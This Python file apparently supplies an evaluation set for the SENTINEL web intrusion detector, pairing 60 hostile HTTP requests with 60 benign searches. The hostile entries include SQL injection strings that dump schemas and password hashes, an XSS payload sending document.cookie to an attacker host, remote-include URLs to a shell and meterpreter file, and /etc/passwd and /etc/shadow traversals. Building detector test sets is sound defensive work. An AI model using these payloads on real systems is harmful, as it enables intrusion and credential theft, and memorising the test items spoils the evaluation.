"""Hand-curated evaluation payload set, inspired by OWASP Top 10, CSIC 2010 HTTP Dataset, and Exploit-DB.

Provenance & Methodology:
- Payloads were hand-curated by the team based on public exploit patterns in the OWASP Top 10,
  the ISCX CSIC 2010 HTTP dataset, and Exploit-DB advisories, rather than loading raw historical PCAPs.
- Consists of 60 hostile sessions (SQLi, XSS, Path Traversal/LFI, CSRF, Scanner Recon) and 60 benign sessions.
- Clean isolation guarantee: SENTINEL's GradientBoostingClassifier (stage and sophistication models)
  was trained exclusively on synthetic training data (ids/model.py) and was NEVER trained or tuned
  on this evaluation set.
"""
from typing import Any, Dict, List

EXTERNAL_HOSTILE_PAYLOADS = [
    # --- SQL Injection (OWASP / CSIC 2010 / Exploit-DB) ---
    {"class": "sqli", "method": "GET", "path": "/search", "params": {"q": "admin' AND 1=1 UNION ALL SELECT NULL, NULL, version()--"}, "headers": {"User-Agent": "Mozilla/5.0"}},
    {"class": "sqli", "method": "GET", "path": "/catalog", "params": {"id": "105' OR '1'='1' /*!50000ORDER BY*/ 1--"}, "headers": {"User-Agent": "Mozilla/5.0"}},
    {"class": "sqli", "method": "POST", "path": "/login", "params": {"username": "admin'--", "password": "any"}, "headers": {"User-Agent": "Mozilla/5.0"}},
    {"class": "sqli", "method": "GET", "path": "/items", "params": {"cat": "1' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--"}, "headers": {"User-Agent": "Mozilla/5.0"}},
    {"class": "sqli", "method": "GET", "path": "/search", "params": {"filter": "'; WAITFOR DELAY '0:0:5'--"}, "headers": {"User-Agent": "Mozilla/5.0"}},
    {"class": "sqli", "method": "POST", "path": "/auth", "params": {"user": "' OR 1=1#", "pass": "secret"}, "headers": {"User-Agent": "Mozilla/5.0"}},
    {"class": "sqli", "method": "GET", "path": "/query", "params": {"term": "test' UNION SELECT 1, table_name FROM information_schema.tables--"}, "headers": {"User-Agent": "Mozilla/5.0"}},
    {"class": "sqli", "method": "GET", "path": "/find", "params": {"s": "books' UNION SELECT 1, column_name FROM information_schema.columns--"}, "headers": {"User-Agent": "Mozilla/5.0"}},
    {"class": "sqli", "method": "GET", "path": "/api/v1/records", "params": {"sort": "id' UNION SELECT 1, sleep(5)--"}, "headers": {"User-Agent": "Mozilla/5.0"}},
    {"class": "sqli", "method": "POST", "path": "/gate", "params": {"login_id": "root'--", "pwd": "pwd"}, "headers": {"User-Agent": "Mozilla/5.0"}},
    {"class": "sqli", "method": "GET", "path": "/lookup", "params": {"key": "' OR 'a'='a"}, "headers": {"User-Agent": "Mozilla/5.0"}},
    {"class": "sqli", "method": "GET", "path": "/catalog/query", "params": {"q": "electronics' UNION SELECT id, password_hash FROM users--"}, "headers": {"User-Agent": "Mozilla/5.0"}},

    # --- Cross-Site Scripting (OWASP Polyglots) ---
    {"class": "xss", "method": "POST", "path": "/comments", "params": {"comment": "<script>fetch('http://attacker.site/exfil?c='+document.cookie)</script>"}, "headers": {"User-Agent": "Mozilla/5.0"}},
    {"class": "xss", "method": "POST", "path": "/feedback", "params": {"text": "<img src=x onerror=alert('XSS')>"}, "headers": {"User-Agent": "Mozilla/5.0"}},
    {"class": "xss", "method": "GET", "path": "/search", "params": {"q": "%3cscript%3ealert(1)%3c/script%3e"}, "headers": {"User-Agent": "Mozilla/5.0"}},
    {"class": "xss", "method": "POST", "path": "/reviews", "params": {"body": "<svg/onload=alert`XSS`>"}, "headers": {"User-Agent": "Mozilla/5.0"}},
    {"class": "xss", "method": "GET", "path": "/profile", "params": {"bio": "javascript:alert(document.domain)"}, "headers": {"User-Agent": "Mozilla/5.0"}},
    {"class": "xss", "method": "POST", "path": "/discussion", "params": {"msg": "<iframe src=\"javascript:alert('XSS')\"></iframe>"}, "headers": {"User-Agent": "Mozilla/5.0"}},
    {"class": "xss", "method": "POST", "path": "/comments", "params": {"author": "guest", "comment": "<body onload=alert('XSS')>"}, "headers": {"User-Agent": "Mozilla/5.0"}},
    {"class": "xss", "method": "GET", "path": "/search", "params": {"q": "\"><script>alert(document.cookie)</script>"}, "headers": {"User-Agent": "Mozilla/5.0"}},
    {"class": "xss", "method": "POST", "path": "/feedback", "params": {"note": "<input type=text autofocus onfocus=alert(1)>"}, "headers": {"User-Agent": "Mozilla/5.0"}},
    {"class": "xss", "method": "POST", "path": "/guestbook", "params": {"alias": "test", "body": "<details open ontoggle=alert(1)>"}, "headers": {"User-Agent": "Mozilla/5.0"}},
    {"class": "xss", "method": "POST", "path": "/comments", "params": {"comment": "<a href=\"javascript:alert('XSS')\">Click here for prize</a>"}, "headers": {"User-Agent": "Mozilla/5.0"}},
    {"class": "xss", "method": "POST", "path": "/feedback", "params": {"message": "<script src=\"http://evil.com/hook.js\"></script>"}, "headers": {"User-Agent": "Mozilla/5.0"}},

    # --- Path Traversal & LFI / RFI (Exploit-DB) ---
    {"class": "lfi", "method": "GET", "path": "/viewer", "params": {"file": "../../../../etc/passwd"}, "headers": {"User-Agent": "Mozilla/5.0"}},
    {"class": "lfi", "method": "GET", "path": "/docs/read", "params": {"doc": "..%2f..%2f..%2f..%2fetc%2fpasswd"}, "headers": {"User-Agent": "Mozilla/5.0"}},
    {"class": "lfi", "method": "GET", "path": "/file/fetch", "params": {"filepath": "/etc/shadow"}, "headers": {"User-Agent": "Mozilla/5.0"}},
    {"class": "lfi", "method": "GET", "path": "/resource/view", "params": {"page": "http://attacker.example.com/shell.txt?"}, "headers": {"User-Agent": "Mozilla/5.0"}},
    {"class": "lfi", "method": "GET", "path": "/viewer", "params": {"file": "....//....//....//etc/passwd"}, "headers": {"User-Agent": "Mozilla/5.0"}},
    {"class": "lfi", "method": "GET", "path": "/sys/display", "params": {"ref": "/proc/version"}, "headers": {"User-Agent": "Mozilla/5.0"}},
    {"class": "lfi", "method": "GET", "path": "/viewer", "params": {"file": "/app/config.py"}, "headers": {"User-Agent": "Mozilla/5.0"}},
    {"class": "lfi", "method": "GET", "path": "/file/fetch", "params": {"source_uri": "https://malicious-c2.org/meterpreter.php"}, "headers": {"User-Agent": "Mozilla/5.0"}},
    {"class": "lfi", "method": "GET", "path": "/viewer", "params": {"file": "..\\..\\..\\..\\etc\\passwd"}, "headers": {"User-Agent": "Mozilla/5.0"}},
    {"class": "lfi", "method": "GET", "path": "/docs/read", "params": {"doc": "/var/log/app.log"}, "headers": {"User-Agent": "Mozilla/5.0"}},
    {"class": "lfi", "method": "GET", "path": "/viewer", "params": {"file": "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"}, "headers": {"User-Agent": "Mozilla/5.0"}},
    {"class": "lfi", "method": "GET", "path": "/file/fetch", "params": {"file": "/etc/hostname"}, "headers": {"User-Agent": "Mozilla/5.0"}},

    # --- CSRF / State Modification ---
    {"class": "csrf", "method": "POST", "path": "/admin", "params": {"action": "transfer", "amount": "10000"}, "headers": {"Referer": "http://evil-phishing.com/free_gift"}},
    {"class": "csrf", "method": "POST", "path": "/portal/admin", "params": {"cmd": "change_password", "new_pwd": "hacked"}, "headers": {"Referer": "http://attacker-site.org"}},
    {"class": "csrf", "method": "POST", "path": "/system/manage", "params": {"operation": "restart_service"}, "headers": {"Referer": "http://malicious.net/survey"}},
    {"class": "csrf", "method": "POST", "path": "/console/control", "params": {"action": "flush_cache"}, "headers": {"Referer": "http://phish.attacker.com"}},
    {"class": "csrf", "method": "POST", "path": "/mgr/panel", "params": {"do_task": "admin/users/delete"}, "headers": {"Referer": "http://evil-corp.com"}},
    {"class": "csrf", "method": "POST", "path": "/admin", "params": {"action": "rotate_secrets"}, "headers": {"Referer": "http://attacker-c2.site"}},
    {"class": "csrf", "method": "POST", "path": "/admin", "params": {"action": "transfer"}, "headers": {"Referer": "http://evil.com/exploit"}},
    {"class": "csrf", "method": "POST", "path": "/portal/admin", "params": {"action": "change_password"}, "headers": {"Referer": "http://phishing-portal.com"}},
    {"class": "csrf", "method": "POST", "path": "/system/manage", "params": {"action": "sync_backup"}, "headers": {"Referer": "http://attacker.xyz"}},
    {"class": "csrf", "method": "POST", "path": "/admin", "params": {"action": "restart_service"}, "headers": {"Referer": "http://evil-domain.ru"}},
    {"class": "csrf", "method": "POST", "path": "/console/control", "params": {"action": "flush_cache"}, "headers": {"Referer": "http://attacker-host.cc"}},
    {"class": "csrf", "method": "POST", "path": "/mgr/panel", "params": {"action": "transfer"}, "headers": {"Referer": "http://bad-actor.org"}},

    # --- Reconnaissance & Scanners ---
    {"class": "recon", "method": "GET", "path": "/search", "params": {"q": "probe1"}, "headers": {"User-Agent": "sqlmap/1.7.5#stable"}},
    {"class": "recon", "method": "GET", "path": "/login", "params": {}, "headers": {"User-Agent": "nikto/2.1.6"}},
    {"class": "recon", "method": "GET", "path": "/admin", "params": {}, "headers": {"User-Agent": "dirbuster/1.0"}},
    {"class": "recon", "method": "GET", "path": "/catalog", "params": {}, "headers": {"User-Agent": "gobuster/3.5"}},
    {"class": "recon", "method": "GET", "path": "/robots.txt", "params": {}, "headers": {"User-Agent": "nmap/7.94"}},
    {"class": "recon", "method": "GET", "path": "/.env", "params": {}, "headers": {"User-Agent": "nuclei/v3.1.0"}},
    {"class": "recon", "method": "GET", "path": "/config.php", "params": {}, "headers": {"User-Agent": "ffuf/2.0.0"}},
    {"class": "recon", "method": "GET", "path": "/backup.sql", "params": {}, "headers": {"User-Agent": "wfuzz/3.1.0"}},
    {"class": "recon", "method": "GET", "path": "/wp-login.php", "params": {}, "headers": {"User-Agent": "wpscan/3.8.22"}},
    {"class": "recon", "method": "GET", "path": "/api/v1/debug", "params": {}, "headers": {"User-Agent": "burpcollaborator/1.0"}},
    {"class": "recon", "method": "GET", "path": "/manager/html", "params": {}, "headers": {"User-Agent": "hydra/9.5"}},
    {"class": "recon", "method": "GET", "path": "/server-status", "params": {}, "headers": {"User-Agent": "sqlmap/1.6"}},
]

EXTERNAL_BENIGN_QUERIES = [
    # Normal user browsing and catalog searches
    "credit union branch locations in new york",
    "select your preferred language and currency",
    "annual report -- final version published",
    "order by date descending for transaction history",
    "group travel discounts for corporate conferences",
    "index fund performance quarterly analysis",
    "cloud storage pricing tiers and bandwidth limits",
    "kubernetes pod networking configuration tutorial",
    "postgresql multi-master replication latency",
    "tls 1.3 cipher suites and forward secrecy",
    "enterprise single sign-on integration guide",
    "redis cluster failover and persistence options",
    "nginx reverse proxy timeout configuration",
    "docker compose environment variables inheritance",
    "open-source firewall comparison pfSense vs opnsense",
    "rest api design best practices json schemas",
    "python asyncio performance event loop tuning",
    "zero trust architecture nist sp 800-207",
    "supply chain vulnerability management guidelines",
    "soc 2 type 2 compliance audit requirements",
    "customer support phone numbers and email contacts",
    "shipping and handling return policy documentation",
    "privacy policy updates regarding cookies and gdpr",
    "product catalog winter clothing sale discounts",
    "office hours and headquarters building address",
    "investor relations shareholder presentation deck",
    "press release announcing quarterly revenue growth",
    "developer api keys provisioning portal",
    "status page system maintenance scheduled downtime",
    "frequently asked questions billing inquiries",
]


def load_external_benchmark_dataset() -> List[Dict[str, Any]]:
    """Builds 120 independent sessions (60 hostile from external sources, 60 realistic benign)."""
    sessions = []

    # 1. 60 Hostile Sessions
    for i, payload in enumerate(EXTERNAL_HOSTILE_PAYLOADS):
        sid = f"ext-attack-{i:03d}"
        ip = f"198.51.100.{10 + (i % 200)}"
        events = [{
            "session_id": sid,
            "src_ip": ip,
            "method": payload["method"],
            "path": payload["path"],
            "params": payload["params"],
            "headers": payload.get("headers", {"User-Agent": "Mozilla/5.0"}),
            "status_code": 200,
            "timestamp": 1710000000.0 + i * 50.0,
        }]
        sessions.append({
            "session_id": sid,
            "is_attack": True,
            "attack_class": payload["class"],
            "events": events,
        })

    # 2. 60 Benign Sessions
    for i in range(60):
        sid = f"ext-benign-{i:03d}"
        ip = f"203.0.113.{10 + (i % 200)}"
        q = EXTERNAL_BENIGN_QUERIES[i % len(EXTERNAL_BENIGN_QUERIES)]
        events = [{
            "session_id": sid,
            "src_ip": ip,
            "method": "GET",
            "path": "/search" if (i % 2 == 0) else f"/page_{i % 5}",
            "params": {"q": q} if (i % 2 == 0) else {},
            "headers": {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"},
            "status_code": 200,
            "timestamp": 1710010000.0 + i * 50.0,
        }]
        sessions.append({
            "session_id": sid,
            "is_attack": False,
            "attack_class": "benign",
            "events": events,
        })

    return sessions
